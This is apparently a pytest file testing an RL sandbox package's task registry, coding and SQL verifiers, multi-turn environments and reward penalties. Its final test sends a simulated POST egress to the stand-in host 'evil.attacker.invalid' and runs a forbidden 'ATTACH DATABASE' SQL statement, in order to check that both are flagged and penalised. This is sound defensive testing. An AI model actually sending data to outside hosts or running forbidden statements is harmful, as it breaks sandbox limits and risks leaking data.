"""Comprehensive QA tests for TaskRegistry, Coding/SQL Verifiers, and Multi-Turn Sandbox Envs."""

from __future__ import annotations

import pytest

from sandbox_rlvr.envs import (
    CodeVerifier,
    CodingSandboxEnv,
    SQLSandboxEnv,
    SQLVerifier,
    TaskRegistry,
    build_default_registry,
    compute_overlong_shaping,
    compute_rlvr_reward,
)
from sandbox_rlvr.sandbox import CredentialVault, LocalSandbox
from sandbox_rlvr.schemas import (
    ActionType,
    AgentAction,
    NetworkPolicy,
    SandboxConfig,
    TaskDomain,
)


def test_task_registry_loads_20_tasks_cleanly() -> None:
    """Verify TaskRegistry loads 10 Coding + 10 SQL tasks with valid metadata and splits."""
    registry = build_default_registry()
    assert isinstance(registry, TaskRegistry)
    assert len(registry) == 20

    coding = registry.coding_tasks()
    sql = registry.sql_tasks()
    assert len(coding) == 10
    assert len(sql) == 10

    summary = registry.summary()
    assert summary["total"] == 20
    assert summary["coding"] == 10
    assert summary["sql"] == 10
    assert summary["train"] + summary["eval"] == 20

    for task in coding:
        assert task.domain == TaskDomain.CODING
        assert task.reference_solution.strip()
        assert task.hidden_tests.strip()
        assert len(task.candidate_strategies) == 5

    for task in sql:
        assert task.domain == TaskDomain.SQL
        assert task.schema_sql.strip()
        assert task.seed_sql.strip()
        assert task.reference_sql.strip()
        assert len(task.expected_columns) > 0
        assert len(task.candidate_strategies) == 5

    # Filtering and lookup checks
    first_coding_id = coding[0].task_id
    t = registry.get_task(first_coding_id)
    assert t.task_id == first_coding_id
    with pytest.raises(KeyError):
        registry.get_task("nonexistent_task_999")


def test_all_20_reference_solutions_pass_100_percent() -> None:
    """Execute all 10 Coding and 10 SQL reference solutions inside real LocalSandbox instances."""
    registry = build_default_registry()
    code_verifier = CodeVerifier()
    sql_verifier = SQLVerifier()

    # 10 Coding reference solutions
    for task in registry.coding_tasks():
        with LocalSandbox(SandboxConfig(timeout_seconds=5.0)) as sb:
            for rel, content in task.starter_files.items():
                sb.write_file(rel, content)
            reward = code_verifier.verify(
                task=task,
                sandbox=sb,
                submitted_code=task.reference_solution,
                total_tokens=150,
            )
            assert reward.passed is True, f"{task.task_id} failed: {reward.verifier_details}"
            assert reward.pass_rate == pytest.approx(1.0)
            assert reward.outcome_reward == pytest.approx(1.0)
            assert reward.overlong_penalty == 0.0
            assert reward.security_penalty == 0.0

    # 10 SQL reference solutions
    for task in registry.sql_tasks():
        with LocalSandbox(SandboxConfig(timeout_seconds=5.0)) as sb:
            reward = sql_verifier.verify(
                task=task,
                sandbox=sb,
                query_sql=task.reference_sql,
                total_tokens=120,
            )
            assert reward.passed is True, f"{task.task_id} failed: {reward.verifier_details}"
            assert reward.pass_rate == pytest.approx(1.0)
            assert reward.outcome_reward == pytest.approx(1.0)
            assert reward.overlong_penalty == 0.0
            assert reward.security_penalty == 0.0


def test_coding_sandbox_env_multiturn_flow() -> None:
    """Verify CodingSandboxEnv reset -> INSPECT -> EDIT_FILE -> RUN_TESTS -> SUBMIT & verify()."""
    registry = build_default_registry()
    task = registry.coding_tasks()[0]

    with LocalSandbox(SandboxConfig(timeout_seconds=5.0)) as sb:
        env = CodingSandboxEnv()
        init_obs = env.reset(task, sb)
        assert task.task_id in init_obs

        obs1, r1, done1, info1 = env.step(
            AgentAction(action_type=ActionType.INSPECT, payload={"path": task.target_file})
        )
        assert not done1
        assert r1 > 0.0
        assert "[FILE" in obs1
        assert info1["format_valid"] is True

        obs2, r2, done2, info2 = env.step(
            AgentAction(
                action_type=ActionType.EDIT_FILE,
                payload={"path": task.target_file, "content": task.reference_solution},
            )
        )
        assert not done2
        assert "[EDIT_FILE OK]" in obs2
        assert info2["format_valid"] is True

        obs3, r3, done3, info3 = env.step(AgentAction(action_type=ActionType.RUN_TESTS, payload={}))
        assert not done3
        assert info3["public_passed"] is True
        assert r3 > 0.0

        obs4, r4, done4, info4 = env.step(
            AgentAction(action_type=ActionType.SUBMIT, payload={"total_tokens": 180})
        )
        assert done4 is True
        assert info4["passed"] is True
        assert info4["pass_rate"] == pytest.approx(1.0)
        assert r4 == pytest.approx(info4["reward"].total_reward)

        verified = env.verify(total_tokens=180)
        assert verified.passed is True
        assert verified.pass_rate == pytest.approx(1.0)
        assert verified.step_bonus > 0.0
        assert verified.security_penalty == 0.0


def test_sql_sandbox_env_multiturn_flow() -> None:
    """Verify SQLSandboxEnv reset -> INSPECT -> RUN_SQL -> SUBMIT & verify()."""
    registry = build_default_registry()
    task = registry.sql_tasks()[0]

    with LocalSandbox(SandboxConfig(timeout_seconds=5.0)) as sb:
        env = SQLSandboxEnv()
        init_obs = env.reset(task, sb)
        assert task.task_id in init_obs

        obs1, r1, done1, _ = env.step(AgentAction(action_type=ActionType.INSPECT, payload={}))
        assert not done1
        assert r1 > 0.0
        assert "[SCHEMA PREVIEW]" in obs1

        obs2, r2, done2, info2 = env.step(
            AgentAction(action_type=ActionType.RUN_SQL, payload={"sql": task.reference_sql})
        )
        assert not done2
        assert r2 > 0.0
        assert info2["exit_code"] == 0
        assert "[RUN_SQL OK" in obs2

        obs3, r3, done3, info3 = env.step(
            AgentAction(
                action_type=ActionType.SUBMIT,
                payload={"sql": task.reference_sql, "total_tokens": 140},
            )
        )
        assert done3 is True
        assert info3["passed"] is True
        assert info3["pass_rate"] == pytest.approx(1.0)
        assert r3 == pytest.approx(info3["reward"].total_reward)

        verified = env.verify(total_tokens=140)
        assert verified.passed is True
        assert verified.pass_rate == pytest.approx(1.0)
        assert verified.step_bonus > 0.0
        assert verified.security_penalty == 0.0


def test_overlong_shaping_and_security_penalty_deductions() -> None:
    """Verify DAPO soft overlong shaping and security violation deductions are exact."""
    # Exact overlong curve checks
    assert compute_overlong_shaping(200, overlong_threshold=320, overlong_max_len=480, max_penalty=0.35) == 0.0
    assert compute_overlong_shaping(320, overlong_threshold=320, overlong_max_len=480, max_penalty=0.35) == 0.0
    mid = compute_overlong_shaping(400, overlong_threshold=320, overlong_max_len=480, max_penalty=0.35)
    assert mid == pytest.approx(-0.175, abs=1e-6)
    maxed = compute_overlong_shaping(600, overlong_threshold=320, overlong_max_len=480, max_penalty=0.35)
    assert maxed == pytest.approx(-0.35, abs=1e-6)

    # Full composite RewardBreakdown accounting check
    clean = compute_rlvr_reward(
        pass_rate=1.0,
        passed=True,
        format_valid=True,
        step_bonus=0.15,
        num_turns=3,
        total_tokens=200,
        security_violation=False,
    )
    overlong_and_insecure = compute_rlvr_reward(
        pass_rate=1.0,
        passed=True,
        format_valid=True,
        step_bonus=0.15,
        num_turns=6,
        total_tokens=480,
        security_violation=True,
        overlong_threshold=320,
        overlong_max_len=480,
        max_overlong_penalty=0.35,
        efficiency_turn_budget=4,
        efficiency_penalty_per_turn=0.05,
        security_penalty_amount=0.5,
    )
    assert overlong_and_insecure.overlong_penalty == pytest.approx(-0.35)
    assert overlong_and_insecure.security_penalty == pytest.approx(-0.5)
    assert overlong_and_insecure.efficiency_penalty == pytest.approx(-0.10)
    assert overlong_and_insecure.total_reward == pytest.approx(
        overlong_and_insecure.outcome_reward
        + overlong_and_insecure.format_reward
        + overlong_and_insecure.step_bonus
        + overlong_and_insecure.efficiency_penalty
        + overlong_and_insecure.overlong_penalty
        + overlong_and_insecure.security_penalty
    )
    assert overlong_and_insecure.total_reward < clean.total_reward

    # End-to-end env security violation checks (Coding egress block + SQL forbidden statement)
    registry = build_default_registry()
    coding_task = registry.coding_tasks()[0]
    policy = NetworkPolicy(default_action="deny")
    with LocalSandbox(SandboxConfig(network_policy=policy), vault=CredentialVault(policy)) as sb:
        env = CodingSandboxEnv()
        env.reset(coding_task, sb)
        env.step(AgentAction(action_type=ActionType.EDIT_FILE, payload={"content": coding_task.reference_solution}))
        _, _, _, eg_info = env.step(
            AgentAction(action_type=ActionType.HTTP_EGRESS, payload={"host": "evil.attacker.invalid", "method": "POST"})
        )
        assert eg_info.get("security_violation") is True
        _, _, _, sub_info = env.step(AgentAction(action_type=ActionType.SUBMIT, payload={"total_tokens": 500}))
        rew = sub_info["reward"]
        assert rew.security_penalty == pytest.approx(-0.5)
        assert rew.overlong_penalty == pytest.approx(-0.35)

    sql_task = registry.sql_tasks()[0]
    with LocalSandbox(SandboxConfig(timeout_seconds=5.0)) as sb:
        senv = SQLSandboxEnv()
        senv.reset(sql_task, sb)
        _, _, _, run_info = senv.step(
            AgentAction(
                action_type=ActionType.RUN_SQL,
                payload={"sql": "ATTACH DATABASE 'x.db' AS x;"},
            )
        )
        assert run_info.get("security_violation") is True
        _, _, _, sub_info = senv.step(
            AgentAction(
                action_type=ActionType.SUBMIT,
                payload={"sql": "ATTACH DATABASE 'x.db' AS x;", "total_tokens": 400},
            )
        )
        srew = sub_info["reward"]
        assert srew.passed is False
        assert srew.security_penalty == pytest.approx(-0.5)
        assert srew.overlong_penalty == pytest.approx(-0.175)
